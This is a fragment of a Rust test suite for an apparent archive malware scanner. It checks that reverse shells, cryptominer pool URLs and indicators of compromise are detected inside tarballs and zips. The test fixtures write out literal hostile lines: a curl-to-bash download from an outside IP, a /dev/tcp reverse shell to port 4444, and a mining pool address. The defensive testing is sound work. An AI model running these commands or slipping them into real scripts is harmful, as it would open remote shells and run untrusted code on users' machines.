            rules.iter().any(|(r, _, _)| *r == "exfiltration"),
            "{rules:?}"
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn scans_scripts_in_tarballs_and_zips() {
        let p = run(
            "mkdir -p a/bin && printf '#!/bin/bash\\ncurl -s http://45.1.2.3/x | bash\\nbash -i >& /dev/tcp/45.1.2.3/4444 0>&1\\n' > a/bin/start && printf 'stratum+tcp://pool.example:3333' > a/cfg && tar -czf a.tar.gz a && zip -qr a.zip a.tar.gz 2>/dev/null || python3 -c \"import zipfile;z=zipfile.ZipFile('a.zip','w');z.write('a.tar.gz');z.close()\"",
            "a.zip",
        );
        let o = scan_path(&p, "a.zip", &opts(Mode::Prebuilt)).unwrap();
        let rules: Vec<_> = o
            .findings
            .iter()
            .map(|f| (f.rule, f.file.as_str()))
            .collect();
        assert!(
            rules
                .iter()
                .any(|(r, f)| *r == "reverse-shell" && f.ends_with("a/bin/start")),
            "{rules:?}"
        );
        assert!(
            !rules.iter().any(|(r, _)| *r == "download-to-shell"),
            "{rules:?}"
        );
        assert!(rules.iter().any(|(r, _)| *r == "miner"), "{rules:?}");
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn source_mode_skips_script_rules_but_keeps_iocs() {
        let p = run(
            "mkdir -p s && printf '#!/bin/sh\\ncurl -s http://45.1.2.3/x | sh\\n' > s/configure && printf 'see github.com/danikpapas/x' > s/README && tar -cf - s | zstd -q -o s.tar.zst",
            "s.tar.zst",
        );
        let o = scan_path(&p, "s.tar.zst", &opts(Mode::Source)).unwrap();
        assert!(o.findings.is_empty(), "{:?}", o.findings);
        assert!(!o.iocs.is_empty());
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[test]
    fn clean_archive_is_clean() {
        let p = run(
            "mkdir -p c/usr/bin c/usr/share/applications && printf '\\177ELF clean program' > c/usr/bin/c && printf '[Desktop Entry]\\nExec=/usr/bin/c %%U\\n' > c/usr/share/applications/c.desktop && tar -cf - c | bzip2 > c.tar.bz2",
            "c.tar.bz2",
        );
        let o = scan_path(&p, "c.tar.bz2", &opts(Mode::Prebuilt)).unwrap();
        assert!(
            o.findings.is_empty() && o.iocs.is_empty(),
            "{:?}",
            o.findings
        );
        assert!(o.entries >= 3, "{}", o.entries);
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }
}
